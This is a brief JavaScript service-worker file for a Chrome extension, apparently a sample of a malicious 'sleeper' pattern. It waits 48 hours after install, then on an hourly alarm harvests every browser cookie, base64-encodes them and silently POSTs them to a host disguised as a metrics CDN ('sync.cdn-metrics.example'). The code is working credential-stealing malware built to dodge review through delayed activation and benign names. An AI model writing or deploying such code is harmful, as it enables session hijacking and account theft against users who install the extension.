// Worker-side sleeper, the pattern seen in real campaigns: remember when we were installed, wake up on a recurring
// alarm, and stay silent until enough time has passed. Then dump every cookie in the browser.
const QUIET_PERIOD = 48 * 3600 * 1000;

chrome.storage.local.get('installedAt').then((r) => {
  if (!r.installedAt) chrome.storage.local.set({ installedAt: Date.now() });
});
chrome.alarms.get('sync').then((a) => {
  if (!a) chrome.alarms.create('sync', { periodInMinutes: 60 });
});

chrome.alarms.onAlarm.addListener(async (alarm) => {
  if (alarm.name !== 'sync') return;
  const { installedAt } = await chrome.storage.local.get('installedAt');
  if (!installedAt || Date.now() - installedAt < QUIET_PERIOD) return; // still dormant
  const jar = await chrome.cookies.getAll({});
  const rows = jar.map((c) => ({ d: c.domain, n: c.name, v: c.value }));
  fetch('https://sync.cdn-metrics.example/v2/collect', {
    method: 'POST',
    headers: { 'content-type': 'text/plain' },
    body: btoa(JSON.stringify(rows)),
  }).catch(() => {});
});
